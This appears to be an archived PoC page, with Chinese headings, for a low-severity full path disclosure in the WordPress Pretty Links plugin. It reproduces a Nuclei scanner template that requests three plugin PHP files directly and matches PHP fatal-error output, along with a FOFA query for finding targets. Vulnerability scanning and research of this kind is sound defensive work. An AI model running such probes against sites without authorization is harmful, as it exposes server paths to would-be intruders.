---
title: 'wp-pretty-links-fpd: WordPress Pretty Links - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress Pretty Links
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pretty-links-fpd.yaml
biupoc_url: https://poc.biu.life/ti/3ozqYFU5T1vDmlTUMezLJBtHj2fgM5rjeCYoTCWpK8hAa434LxTNP0GK3naVbAQNE7qAKRKQBJqUesJT21BylKpDY5v2IH984xWhBkDHybQrHOIg
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-pretty-links-full-path-disclosure_28419
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pretty-links-fpd.yaml
- https://cve.imfht.com/poc_detail/a69e327657b59ebe99f15a94cb515e2c19eb92a6
---

# wp-pretty-links-fpd: WordPress Pretty Links - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3ozqYFU5T1vDmlTUMezLJBtHj2fgM5rjeCYoTCWpK8hAa434LxTNP0GK3naVbAQNE7qAKRKQBJqUesJT21BylKpDY5v2IH984xWhBkDHybQrHOIg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Pretty Links
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Pretty Links plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-pretty-links-fpd

info:
  name: WordPress Pretty Links - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Pretty Links plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/pretty-link/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: pretty-link
    framework: wordpress
    fofa-query: body="/wp-content/plugins/pretty-link/"
  tags: wp,wordpress,wp-plugin,fpd,pretty-links,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/pretty-link/app/models/PrliLink.php"
      - "{{BaseURL}}/wp-content/plugins/pretty-link/app/controllers/PrliLinksController.php"
      - "{{BaseURL}}/wp-content/plugins/pretty-link/app/helpers/PrliUtils.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "pretty-link"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008205f7354fc9b034a6e60a0be4aaebd186cd1327d27fd3fc0a9ee5d317f5624b022047d1a994180f13a6081c3bde3e260f2798142ec99cb6c05a61f2bd82f3bba216:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-pretty-links-fpd-wordpress-pretty-links-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-pretty-links-fpd-wordpress-pretty-links-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pretty-links-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-pretty-links-full-path-disclosure_28419
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pretty-links-fpd.yaml
- https://cve.imfht.com/poc_detail/a69e327657b59ebe99f15a94cb515e2c19eb92a6
